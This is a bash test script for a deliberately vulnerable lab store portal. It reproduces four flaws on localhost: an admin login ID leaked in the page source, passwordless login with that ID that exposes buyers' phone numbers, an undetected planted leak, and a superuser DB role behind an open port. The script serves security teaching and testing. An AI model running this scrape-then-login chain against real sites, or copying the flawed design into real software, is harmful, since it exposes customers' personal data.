#!/usr/bin/env bash
# main（脆弱性のある構成）で、4つの層の問題がそのまま起きることを確かめる。
# 1件でも想定と違えば終了コード 1 で止まる。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-23320}"
DIRECT_PORT="${LAB_DIRECT_PORT:-23321}"
BASE_URL="http://127.0.0.1:${PORT}"
SERVICE_ID="lab-store-portal"

TMP_DIR="$(mktemp -d)"
ORIG_ST1004_ID=""
ORIG_ST1003_COPY=""
DIRTY_L3=0

cleanup() {
  if [[ "$DIRTY_L3" -eq 1 ]]; then
    if [[ -n "$ORIG_ST1004_ID" ]]; then
      pg "UPDATE store_accounts SET admin_login_id = '${ORIG_ST1004_ID}' WHERE store_id = (SELECT store_id FROM stores WHERE store_code = 'ST-1004');" >/dev/null 2>&1 || true
    fi
    if [[ -n "$ORIG_ST1003_COPY" ]]; then
      pg "UPDATE stores SET catch_copy = \$lab_r\$${ORIG_ST1003_COPY}\$lab_r\$ WHERE store_code = 'ST-1003';" >/dev/null 2>&1 || true
    fi
  fi
  rm -rf "$TMP_DIR"
}
trap cleanup EXIT

fail() { echo "FAIL: $*" >&2; exit 1; }
pg() { docker compose exec -T db psql -U postgres -d lab_store_portal -t -A -v ON_ERROR_STOP=1 -c "$1"; }

echo "=== [0] Waiting for ${SERVICE_ID} (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="lab-store-portal" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
[[ "$ready_ok" -eq 1 ]] || fail "${SERVICE_ID} did not become ready on ${BASE_URL} (another service on this port?)"

echo "=== [1] Page-source layer: admin login ID is hidden on screen but present in the page source ==="
db_id="$(pg "SELECT a.admin_login_id FROM store_accounts a JOIN stores s ON s.store_id = a.store_id WHERE s.store_code = 'ST-1001';")"
[[ -n "$db_id" ]] || fail "could not read ST-1001 admin_login_id from db"
code_page="$(curl -s -o "$TMP_DIR/page.html" -w '%{http_code}' -m 5 "${BASE_URL}/stores/ST-1001")"
code_api="$(curl -s -o "$TMP_DIR/api.json" -w '%{http_code}' -m 5 "${BASE_URL}/api/stores/ST-1001")"
[[ "$code_page" == "200" && "$code_api" == "200" ]] || fail "store page/api status page=${code_page} api=${code_api}"

python3 - "$TMP_DIR/page.html" "$TMP_DIR/api.json" "$db_id" "$TMP_DIR/leaked_id" <<'PY'
import json, pathlib, re, sys

html_body = pathlib.Path(sys.argv[1]).read_text(encoding="utf-8")
api = json.loads(pathlib.Path(sys.argv[2]).read_text(encoding="utf-8"))
db_id = sys.argv[3]

m = re.search(r'<script id="store-data" type="application/json">(.*?)</script>', html_body, re.S)
if not m:
    sys.exit("FAIL: script#store-data not found")
embedded = json.loads(m.group(1))
if embedded.get("admin_login_id") != db_id:
    sys.exit(f"FAIL: embedded store-data does not carry the admin login id: {sorted(embedded)}")
if f"admin_login_id={db_id}" not in html_body:
    sys.exit("FAIL: render-debug comment with admin login id not found")
if api.get("admin_login_id") != db_id:
    sys.exit("FAIL: /api/stores/ST-1001 does not carry the admin login id")

visible = re.sub(r"<script.*?</script>", " ", html_body, flags=re.S)
visible = re.sub(r"<!--.*?-->", " ", visible, flags=re.S)
visible = re.sub(r"<[^>]+>", " ", visible)
if db_id in visible:
    sys.exit("FAIL: id is shown on screen (expected: only in the page source)")
if "デモ雑貨ストア" not in visible:
    sys.exit("FAIL: store name is not rendered on screen")

pathlib.Path(sys.argv[4]).write_text(embedded["admin_login_id"], encoding="utf-8")
print(f"REPRODUCED [1]: id {db_id[:4]}... is not on screen but is in script#store-data, the render-debug comment and /api/stores/ST-1001.")
PY

echo "=== [2] Login layer: the id taken from the page source logs in without a password ==="
leaked_id="$(cat "$TMP_DIR/leaked_id")"
body="$(python3 -c 'import json,sys; print(json.dumps({"login_id": sys.argv[1]}))' "$leaked_id")"
code_login="$(curl -s -o "$TMP_DIR/login.json" -w '%{http_code}' -m 5 -H 'Content-Type: application/json' --data "$body" "${BASE_URL}/seller/login")"
[[ "$code_login" == "200" ]] || fail "id-only login expected 200 on vulnerable main, got ${code_login}"
token="$(python3 -c 'import json,sys; print(json.load(open(sys.argv[1]))["token"])' "$TMP_DIR/login.json")"
[[ -n "$token" ]] || fail "id-only login returned no token"
code_orders="$(curl -s -o "$TMP_DIR/orders.json" -w '%{http_code}' -m 5 -H "Authorization: Bearer ${token}" "${BASE_URL}/seller/api/orders")"
[[ "$code_orders" == "200" ]] || fail "orders with id-only session expected 200, got ${code_orders}"
python3 - "$TMP_DIR/orders.json" <<'PY'
import json, pathlib, sys
d = json.loads(pathlib.Path(sys.argv[1]).read_text(encoding="utf-8"))
names = [o.get("buyer_name") for o in d.get("orders", [])]
phones = [o.get("buyer_phone") for o in d.get("orders", [])]
if d.get("store_code") != "ST-1001" or names != ["渡辺 健太", "中村 彩"] or "090-0000-0021" not in phones:
    sys.exit(f"FAIL: unexpected orders body {d}")
print(f"REPRODUCED [2]: id-only login (no password) opened the ST-1001 orders: buyers={names}.")
PY

echo "=== [3] Monitor layer: a planted leak on a store page is not detected ==="
pre_max="$(pg "SELECT coalesce(max(alert_id), 0) FROM exposure_alerts;")"
canary="LID-$(python3 -c 'import secrets; h=secrets.token_hex(6).upper(); print(h[:4]+"-"+h[4:8]+"-"+h[8:12])')"
ORIG_ST1004_ID="$(pg "SELECT admin_login_id FROM store_accounts WHERE store_id = (SELECT store_id FROM stores WHERE store_code = 'ST-1004');")"
ORIG_ST1003_COPY="$(pg "SELECT catch_copy FROM stores WHERE store_code = 'ST-1003';")"
DIRTY_L3=1
pg "UPDATE store_accounts SET admin_login_id = '${canary}' WHERE store_id = (SELECT store_id FROM stores WHERE store_code = 'ST-1004') RETURNING account_id;" >/dev/null
pg "UPDATE stores SET catch_copy = catch_copy || ' 連絡用 ${canary}' WHERE store_code = 'ST-1003' RETURNING store_id;" >/dev/null
page3="$(curl -s -m 5 "${BASE_URL}/stores/ST-1003")"
case "$page3" in
  *"$canary"*) ;;
  *) fail "planted value is not visible on /stores/ST-1003 (positive control failed)" ;;
esac
sleep 10
post_new="$(pg "SELECT count(*) FROM exposure_alerts WHERE alert_id > ${pre_max};")"
pg "UPDATE store_accounts SET admin_login_id = '${ORIG_ST1004_ID}' WHERE store_id = (SELECT store_id FROM stores WHERE store_code = 'ST-1004') RETURNING account_id;" >/dev/null
pg "UPDATE stores SET catch_copy = \$lab_r\$${ORIG_ST1003_COPY}\$lab_r\$ WHERE store_code = 'ST-1003' RETURNING store_id;" >/dev/null
DIRTY_L3=0
[[ "$post_new" == "0" ]] || fail "expected no new exposure_alerts on vulnerable main, got ${post_new}"
echo "REPRODUCED [3]: an admin login id planted on /stores/ST-1003 stayed undetected for 10s (new exposure_alerts = 0)."

echo "=== [4] Config/privilege layer: direct app port is open and the public-page DB role is a superuser ==="
direct_resp="$(curl -fsS -m 3 "http://127.0.0.1:${DIRECT_PORT}/ready" || true)"
printf '%s' "$direct_resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="lab-store-portal" else 1)' 2>/dev/null \
  || fail "expected direct port ${DIRECT_PORT} to serve ${SERVICE_ID}"
docker compose exec -T app python3 - <<'PY'
import os, sys
import psycopg
with psycopg.connect(os.environ["PUBLIC_DATABASE_URL"]) as conn:
    is_super = conn.execute("SELECT usesuper FROM pg_user WHERE usename = current_user").fetchone()[0]
    n_ids = conn.execute("SELECT count(admin_login_id) FROM store_accounts").fetchone()[0]
    n_phone = conn.execute("SELECT count(buyer_phone) FROM orders").fetchone()[0]
if not (is_super is True and n_ids == 4 and n_phone == 5):
    sys.exit(f"FAIL: expected superuser public role reading all ids/phones, got super={is_super} ids={n_ids} phones={n_phone}")
print("REPRODUCED [4]: public-page DB role is SUPERUSER and reads store_accounts.admin_login_id and orders.buyer_phone.")
PY
echo "REPRODUCED [4]: direct app port ${DIRECT_PORT} bypasses the gateway."

echo "ALL VULNERABILITY REPRODUCTION CHECKS PASSED"
